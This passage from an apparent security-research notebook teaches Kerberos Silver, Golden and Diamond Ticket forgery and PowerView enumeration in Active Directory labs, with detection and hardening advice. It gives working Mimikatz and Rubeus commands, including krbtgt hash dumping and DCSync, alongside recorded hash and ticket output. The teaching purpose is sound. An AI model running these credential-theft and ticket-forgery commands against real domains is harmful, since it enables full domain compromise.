A Silver Ticket is a forged Kerberos service ticket (TGS) scoped to a particular service on a particular host. Unlike a Golden Ticket, which is built using the `krbtgt` account's key material, a Silver Ticket is built using the password hash of the account running the target service.

The important distinction is scope:

-   **Silver Ticket:** One service on one host.
-   **Golden Ticket:** A forged TGT that can be used to request tickets for services across the domain.
-   **Diamond Ticket:** A legitimately issued TGT that is subsequently modified.

A Silver Ticket is associated with **MITRE ATT&CK T1558.002**.

### 1. Understanding the Service Account

Let's use a SQL Server service as an illustrative example. Suppose a SQL service is registered in Active Directory with this SPN:

``` text
MSSQLSvc/WS1.Adi.com:1433
```

The SPN would be associated with a domain service account, for example `ftp svc` or another dedicated SQL service account. The account name is only an example; the actual service account and SPN must exist in the environment before this scenario is applicable.

A domain user can request a service ticket for an SPN. The returned TGS is encrypted using key material associated with the service account. If the service account uses a weak password, the ticket material may be susceptible to offline password guessing. This is the Kerberoasting stage covered in the previous section.

Once the service account's key material is compromised, it may be possible to forge a service ticket for that service.

### 2. Forging a Silver Ticket with Rubeus

The following is an illustrative command template for an authorized lab. Replace the placeholders with values obtained from the lab; the service account hash and domain SID are deliberately not fabricated here.

**WS1: PowerShell (Administrator)**

``` powershell
Rubeus.exe silver /service:MSSQLSvc/WS1.Adi.com:1433 /rc4:<service_account_NTLM_hash> /sid:<Adi.com_domain_SID> /user:Administrator /ptt
```

![](AD/7/24.png)

A successful run builds a service ticket and attempts to pass it into the current logon session. The key parameters are:

-   `/service`: The target SPN, including the service and host.
-   `/rc4`: The NTLM hash of the account running the target service.
-   `/sid`: The domain SID for `Adi.com`.
-   `/user`: The identity represented in the forged ticket.
-   `/ptt`: Requests that the generated ticket be passed into the current logon session.

**Important:** The command is a template, not a claim that SQL Server is currently installed or configured on WS1. A matching SPN, service account and target service are prerequisites. Ticket acceptance and effective access also depend on the service's authorization checks and configuration.

### 3. Forging a Silver Ticket with Mimikatz

Mimikatz provides a corresponding Silver Ticket workflow through `kerberos::golden`. The `/target` and `/service` parameters identify the specific service and host:

``` text
mimikatz # kerberos::golden /user:Administrator /domain:Adi.com /sid:<Adi.com_domain_SID> /target:WS1.Adi.com /service:MSSQLSvc /rc4:<service_account_NTLM_hash> /ptt
```

![](AD/7/25.png)

Although the command uses the `kerberos::golden` module name, the `/target` and `/service` parameters make this a service-ticket operation rather than a domain-wide Golden Ticket.

### 4. Why Silver Tickets Matter

The ticket can be generated locally using the service account's key material. The service can potentially accept it without a normal TGS request to the Domain Controller, which means the Domain Controller may not have the corresponding service-ticket issuance event.

The trade-off is reach:

-   The ticket is limited to the specified service on the specified host.
-   It does not automatically grant access to every service in the domain.
-   Its effective privileges depend on what the target service accepts and authorizes.
-   Rotating the service account password invalidates tickets forged with the old key material.

From a defensive perspective, protect service-account credentials, use long randomly generated passwords or managed service accounts where appropriate, restrict service-account privileges, and monitor unusual service access patterns on the target host.

---

## 🎟️ Golden Ticket Attack

A Golden Ticket is a forged Kerberos Ticket Granting Ticket (TGT). In an Active Directory domain, the `krbtgt` account's secret is used to protect TGTs. If an attacker obtains the relevant `krbtgt` key material, they may be able to forge TGTs that claim identities and group memberships.

This is a serious post-compromise technique because it can undermine trust in Kerberos authentication across the affected domain.

**Important distinction:** Golden Ticket creation is a separate Kerberos post-compromise technique. It is not a required step in Kerberoasting, and the demonstration below is not part of the AD Genesis lab.

### 1. Identify the `krbtgt` Account Material

In the external lab, the following Mimikatz command was used to query the `krbtgt` account:

``` text
mimikatz # lsadump::lsa /inject /name:krbtgt
```

![](AD/7/22.png)

The recorded output:

``` text
Domain : CONTROLLER / S-1-5-21-849420856-2351964222-986696166

RID  : 000001f6 (502)
User : krbtgt

* Primary
    NTLM : 5508500012cc005cf7082a9a89ebdfdf
    LM   :
  Hash NTLM: 5508500012cc005cf7082a9a89ebdfdf
  ntlm-0  : 5508500012cc005cf7082a9a89ebdfdf
  lm  - 0 : 372f405db05d3cafd27f8e6a4a097b2c

...

* Kerberos
  Default Salt : CONTROLLER.LOCALkrbtgt

  Credentials
    des_cbc_md5 : 64ef5d43922fb35d

...
```

The key details from this output are:

``` text
Domain : CONTROLLER / S-1-5-21-849420856-2351964222-986696166

User : krbtgt

Primary
NTLM : 5508500012cc005cf7082a9a89ebdfdf
```

The domain SID is required to identify the domain in which the ticket is being forged. The `krbtgt` key material is the critical secret used to sign/encrypt the forged ticket material, depending on the Kerberos encryption type.

An alternative version:

```
lsadump::dcsync /user:lunarbank\krbtgt
```

![](AD/7/26.png) 

### 2. Golden Ticket Demonstration

The recorded Mimikatz command was:

``` text
mimikatz # kerberos::golden /user:Administrator /domain:controller.local /sid:S-1-5-21-849420856-2351964222-986696166 /krbtgt:5508500012cc005cf7082a9a89ebdfdf /id:500
```

![](AD/7/23.png)


The command specifies:

-   `kerberos::golden`: Invokes Mimikatz's Golden Ticket functionality.
-   `/user:Administrator`: Sets the identity represented by the forged ticket.
-   `/domain:controller.local`: Specifies the target AD domain.
-   `/sid:...`: Supplies the domain SID.
-   `/krbtgt:...`: Supplies the `krbtgt` NTLM key material from the lab.
-   `/id:500`: Sets the user's RID to 500, the built-in Administrator RID.

The recorded output:

``` text
User       : Administrator
Domain     : controller.local (CONTROLLER)
SID        : S-1-5-21-849420856-2351964222-986696166
User Id    : 500
Groups Id  : *513 512 520 518 519
ServiceKey : 5508500012cc005cf7082a9a89ebdfdf - rc4_hmac_nt
Lifetime   : 11/30/2026 1:00:11 PM ; 11/27/2036 1:00:11 PM
  -> Ticket : ticket.kirbi

* PAC generated
* PAC signed
* EncTicketPart generated
* EncTicketPart encrypted
* KrbCred generated

Final Ticket Saved to file !
```

The output confirms that Mimikatz generated a Kerberos ticket and saved it as:

``` text
ticket.kirbi
```

The displayed group RIDs include:
| RID | Group |
|---:|---|
| 513 | Domain Users |
| 512 | Domain Admins |
| 520 | Group Policy Creator Owners |
| 518 | Schema Admins |
| 519 | Enterprise Admins |

The group memberships shown are claims embedded in the generated ticket. They should not be confused with a verified change to the actual Active Directory account's group memberships.

An alternative version:

```
kerberos::golden /user:Administrator /domain:lunarbank.Adi.com /sid:<domain_SID> /target:LB-SQL01.lunarbank.Adi.com /service:MSSQLSvc /rc4:<svc_sql_rc4_hash> /ptt
```

![](AD/7/26.png)

Similarly, it's Rubeus version is as follows:

```
Rubeus.exe golden /rc4:<krbtgt_hash> /domain:lunarbank.thm /sid:<domain_SID> /user:Administrator /ptt
```

![](AD/7/27.png) 

### 3. About the Final Command

The original session then ran:

``` text
mimikatz # misc::cmd
```

Recorded output:

``` text
Patch OK for 'cmd.exe' from 'DisableCMD' to 'KiwiAndCMD' @ 00007FF6185843B8
```

This output indicates that Mimikatz patched the `cmd.exe` restriction associated with the `DisableCMD` setting. It is **not, by itself, evidence that the Golden Ticket was injected or that the resulting command prompt authenticated as Domain Administrator**.

The earlier `kerberos::golden` output explicitly states that the ticket was saved to `ticket.kirbi`. Ticket generation and ticket use are separate stages. A complete validation would need to establish that the ticket was loaded into the intended logon session and that the resulting Kerberos authentication was accepted by a domain resource.

Therefore, this PoC documents **Golden Ticket generation**. The supplied output does not independently establish successful ticket injection or access to every domain resource.

### Understanding the Impact

A Golden Ticket attack is especially serious because the `krbtgt` account is central to the domain's Kerberos trust model.

If the `krbtgt` secret is compromised, an attacker may be able to forge TGTs that represent privileged identities. This can enable unauthorized access to domain resources and undermine confidence in Kerberos authentication.

From a defensive perspective:

-   Protect Domain Controllers and restrict privileged access.
-   Monitor for unusual Kerberos ticket lifetimes, encryption types and authentication patterns.
-   Investigate unexpected privileged group claims and anomalous ticket activity.
-   If `krbtgt` compromise is confirmed, follow Microsoft's domain recovery guidance for resetting the `krbtgt` password twice, allowing for replication and operational requirements between resets.

---

## 🎟️ Diamond Ticket Attack

A Diamond Ticket takes a different approach from a Golden Ticket. Rather than creating a TGT entirely from scratch, the operator first obtains a genuine TGT from the Domain Controller and then modifies its Privilege Attribute Certificate (PAC).

This generally requires:

-   Valid credentials for a domain account.
-   The relevant `krbtgt` key material, ideally an AES key.
-   The ability to communicate with the Domain Controller.

The technique is associated with **MITRE ATT&CK T1558** as a Kerberos ticket-forgery technique.

### 1. How a Diamond Ticket Works

At a high level, the process is:

1.  Authenticate as a legitimate domain user and request a genuine TGT.
2.  Decrypt the TGT using the relevant `krbtgt` key.
3.  Retrieve and modify the PAC, such as changing the user identity or group membership claims.
4.  Recalculate the required signatures and re-encrypt the modified ticket.
5.  Use the resulting ticket in the intended logon session.

For example, a PAC modification might attempt to add the Domain Admins group RID (`512`) to the ticket's group claims. This does not change the actual user's directory membership; it changes the claims carried in the modified ticket.

### 2. Rubeus Demonstration Template

The following is a parameterized example for an authorized lab. It uses the `Adi.com` domain naming convention and placeholders for environment-specific secrets and account details.

**WS1: PowerShell (Administrator)**

``` powershell
Rubeus.exe diamond /domain:Adi.com /user:<valid_domain_user> /password:<account_password> /dc:DC1.Adi.com /enctype:aes256 /krbkey:<krbtgt_AES256_key> /ticketuser:Administrator /ticketuserid:500 /groups:512 /ptt
```

![](AD/7/28.png) 

Parameter overview:

-   `/domain`: The Active Directory domain, `Adi.com`.
-   `/user` and `/password`: Valid credentials used to request the original TGT.
-   `/dc`: The Domain Controller used for the genuine TGT request.
-   `/enctype:aes256`: Requests the AES-256 encryption type.
-   `/krbkey`: The relevant `krbtgt` AES key.
-   `/ticketuser`: The identity represented in the modified ticket.
-   `/ticketuserid`: The RID associated with that identity.
-   `/groups`: Group RIDs to include in the modified PAC.
-   `/ptt`: Passes the resulting ticket into the current logon session.

The command is a template only. It does not imply that these credentials, keys or group claims exist in the current lab.

### 3. Golden Ticket vs. Diamond Ticket

The main difference is how the TGT is obtained:

-   A **Golden Ticket** is forged without first requesting a genuine TGT from the Domain Controller.
-   A **Diamond Ticket** begins with a genuine TGT issued by the Domain Controller, which is then modified.

Because the Diamond Ticket workflow includes a legitimate authentication exchange, detections that look only for service-ticket requests without a preceding TGT request may not identify it. Using AES key material can also avoid some indicators associated with older RC4-based forged tickets. This does not make the technique invisible: unusual PAC contents, privileged ticket claims, endpoint activity and anomalous authentication patterns may still provide detection opportunities.

### 4. Detection Considerations

The three ticket techniques leave different opportunities for defenders:

-   **Silver Ticket:** The forged service ticket may be presented directly to the target service without a corresponding TGS request to the Domain Controller. Investigate service-side logs and unusual access on the target host.
-   **Golden Ticket:** The forged TGT was not issued by the Domain Controller. Look for unusual ticket lifetimes, unexpected encryption types, anomalous group claims and suspicious Kerberos activity.
-   **Diamond Ticket:** The original TGT request is legitimate, but the ticket is subsequently modified. Detection should correlate authentication events with PAC-related anomalies, endpoint telemetry and unexpected privileged access.

No single indicator is sufficient on its own. Baseline the domain's normal Kerberos encryption types, ticket lifetimes and authentication patterns before treating an anomaly as malicious.

### 5. Key Takeaway
| Attribute | Silver Ticket | Golden Ticket | Diamond Ticket |
|---|---|---|---|
| Ticket type | Service ticket (TGS) | Ticket Granting Ticket (TGT) | Modified, legitimately issued TGT |
| Primary key material | Service account key/hash | `krbtgt` key material | `krbtgt` key material, preferably AES |
| Additional requirement | Target service/SPN | Compromised `krbtgt` material | Valid domain credentials and DC connectivity |
| Scope | One service on one host | Potentially domain-wide | Potentially domain-wide |
| Initial DC interaction | No normal TGS request required for the forged ticket | No genuine TGT request for the forged ticket | Genuine TGT request occurs first |
| Defensive focus | Service-side telemetry and service-account protection | Kerberos anomalies and `krbtgt` protection | Correlation of legitimate authentication with anomalous ticket/PAC behaviour |

The key takeaway is that these techniques differ in the ticket being forged, the key material required, the scope of access and the evidence available to defenders.

---

## 🦅 PowerView

PowerView is a PowerShell-based Active Directory reconnaissance and enumeration tool from the PowerSploit project. It provides functions for querying domain users, groups, computers, domain controllers, trusts, permissions and network shares.

Rather than manually querying individual directory attributes, PowerView offers a collection of commands that make it easier to inspect an Active Directory environment from PowerShell.

**Scope note:** The following demonstration was performed in a separate external lab. It was not part of the AD Genesis lab environment described earlier in this repository. The machine, domain and output below belong to that external environment.

### 1. Load PowerView

On the Windows machine, open an elevated PowerShell session and launch PowerShell with an execution-policy bypass for that process:

**Windows Machine: PowerShell (Administrator)**

``` powershell
powershell -ep bypass
```

Load the PowerView script:

``` powershell
.\Downloads\PowerView.ps1
```

The script loads PowerView's functions into the current PowerShell session. The command itself does not need to produce output to indicate that the functions have been loaded.

> **Note:** An execution-policy bypass does not make a script
> trustworthy. Only run scripts you have inspected and obtained from a
> source you trust. The bypass shown here is for the isolated lab
> demonstration.

### 2. Enumerate Domain Users

Let's start by listing domain user objects and displaying only their common names:

``` powershell
Get-NetUser | select cn
```

The recorded output:

``` text
cn
--
Administrator
Guest
krbtgt
Machine-1
Admin2
Machine-2
SQL Service
POST{P0W3RV13W_FTW}
sshd
```

`Get-NetUser` queries user objects in Active Directory. Selecting the `cn` property keeps the output concise by displaying the Common Name attribute.

This is a useful first step when building an inventory of domain accounts and identifying accounts that may deserve closer review.

### 3. Enumerate Groups with Administrative Names

Next, search for group names containing the word `admin`:

``` powershell
Get-NetGroup -GroupName *admin*
```

Recorded output:

``` text
Administrators
Hyper-V Administrators
Storage Replica Administrators
Schema Admins
Enterprise Admins
Domain Admins
Key Admins
Enterprise Key Admins
DnsAdmins
```

This query is a name-based search. It returns groups whose names match the supplied wildcard; it does **not** establish that every returned group has Domain Admin privileges.

For an assessment, group names are only the starting point. Membership, nested groups and effective permissions must also be reviewed before determining what access a group actually grants.

### 4. Find Network Shares

PowerView also includes functionality for discovering accessible network shares.

Run:

``` powershell
Invoke-ShareFinder
```

Recorded output:

``` text
\\Domain-Controller.CONTROLLER.local\ADMIN$  - Remote Admin
\\Domain-Controller.CONTROLLER.local\C$      - Default share
\\Domain-Controller.CONTROLLER.local\IPC$    - Remote IPC
\\Domain-Controller.CONTROLLER.local\NETLOGON - Logon server share
\\Domain-Controller.CONTROLLER.local\Share   -
\\Domain-Controller.CONTROLLER.local\SYSVOL  - Logon server share
```

A quick explanation of the results:

-   `ADMIN$`: Administrative share associated with the Windows directory.
-   `C$`: Default administrative share for the system drive.
-   `IPC$`: Used for inter-process communication and certain network operations.
-   `NETLOGON`: Domain logon scripts and related domain logon resources.
-   `SYSVOL`: Domain-wide replication share containing Group Policy data and other domain files.
-   `Share`: A separately configured share discovered in this environment.

The presence of a share does not automatically mean that the current account can read or write everything inside it. Access depends on share permissions and the underlying NTFS permissions.

The custom `Share` entry is particularly worth reviewing during an assessment because its purpose and access controls are not apparent from the share name alone.

### 5. Enumerate Domain Computers

To retrieve detailed computer-object information, use:

``` powershell
Get-NetComputer -fulldata
```

The recorded output included the following information for the Domain Controller:

``` text
pwdlastset          : 11/30/2026 11:56:02 AM
logoncount          : 82
msds-generationid   : {162, 67, 36, 236...}
serverreferencebl   : CN=DOMAIN-CONTROLLER,CN=Servers,CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=CONTROLLER,DC=local
badpasswordtime     : 12/31/1600 4:00:00 PM
distinguishedname   : CN=DOMAIN-CONTROLLER,OU=Domain Controllers,DC=CONTROLLER,DC=local
objectclass         : {top, person, organizationalPerson, user...}
lastlogontimestamp  : 11/30/2026 11:56:25 AM
name                : DOMAIN-CONTROLLER
primarygroupid      : 516
```

The command returns a larger set of attributes; the output above is only an excerpt.

Some useful attributes:

-   `pwdlastset`: Password-last-set timestamp for the computer account.
-   `logoncount`: Recorded logon count.
-   `distinguishedname`: The object's full location in the directory.
-   `lastlogontimestamp`: Replicated last-logon timestamp; it is not necessarily an exact real-time logon record.
-   `primarygroupid`: RID of the object's primary group.
-   `objectclass`: Directory object classes associated with the object.

This information can help identify computer accounts, understand their placement in the directory and gather context for further enumeration.

![](AD/7/18.png)

### PowerView Takeaways

PowerView is useful for quickly building an overview of an Active Directory environment:
| Function | Purpose |
|---|---|
| `Get-NetUser` | Enumerates domain user objects. |
| `Get-NetGroup` | Enumerates domain groups. |
| `Invoke-ShareFinder` | Discovers accessible network shares. |
| `Get-NetComputer` | Enumerates domain computer objects. |

The commands demonstrated here cover only a small part of PowerView's functionality. The important point is to correlate the results: users, group memberships, computer objects and share permissions can reveal useful context that is not obvious from any one query.

---

## 📚 References

### My Projects

-   [AD Genesis](https://github.com/AdityaBhatt3010/AD-Genesis)
-   [Kerberos](https://github.com/AdityaBhatt3010/Kerberos)
-   [CrackMapExec -- Active Directory Exploitation & Enumeration](https://github.com/AdityaBhatt3010/CrackMapExec-Active-Directory-Exploitation-and-Enumeration)
-   [BloodHound -- Active Directory Enumeration](https://github.com/AdityaBhatt3010/BloodHound-Active-Directory-Enumeration)

### Tools

-   [CrackMapExec](https://github.com/byt3bl33d3r/CrackMapExec)
-   [BloodHound](https://github.com/SpecterOps/BloodHound)
-   [Impacket](https://github.com/fortra/impacket)
-   [Mimikatz](https://github.com/gentilkiwi/mimikatz)
-   [Rubeus](https://github.com/GhostPack/Rubeus)
-   [Hashcat](https://github.com/hashcat/hashcat)
-   [PowerView / PowerSploit](https://github.com/PowerShellMafia/PowerSploit)
-   [BloodHound.py](https://github.com/dirkjanm/BloodHound.py)
-   [NetExec](https://github.com/Pennyw0rth/NetExec)
-   [Neo4j](https://neo4j.com/)

---

## ☠️ The Hunt Continues

AD Reaper brings together a practical Active Directory assessment workflow: environment preparation, reconnaissance, SMB and WinRM checks, domain enumeration, BloodHound collection, remote execution tooling, credential analysis and Kerberos ticket techniques.

The Kerberos sections now cover the progression from Kerberoasting to Silver, Golden and Diamond Tickets, with the emphasis on understanding what each technique requires, what its scope looks like and what evidence defenders may be able to observe.

This repository is a living technical notebook rather than a claim that every technique was executed in the same environment. The lab demonstrations, external-lab outputs and parameterized examples are identified accordingly so that readers can distinguish observed results from conceptual walkthroughs.

There is still plenty to investigate as AD Reaper evolves:

-   BloodHound graph analysis and attack-path validation.
-   ACL abuse, delegation and privilege escalation.
-   AS-REP Roasting and additional Kerberos attack paths.
-   Lateral movement, persistence and credential exposure.
-   Detection engineering, incident investigation and hardening.

Thanks for following the hunt. If you spot an issue, have a correction or want to contribute, feel free to open an issue or submit a pull request.

**Happy hunting.** 🐉

**Aditya Bhatt**

*Security Research \| Active Directory \| Red Teaming \| Offensive Security*

---

**Disclaimer:** This repository is intended for educational purposes and authorized security research. Some demonstrations were performed in the author's isolated home lab, while other outputs are explicitly identified as originating from separate lab environments; parameterized examples are illustrative. Do not run these techniques against systems without explicit authorization.

---
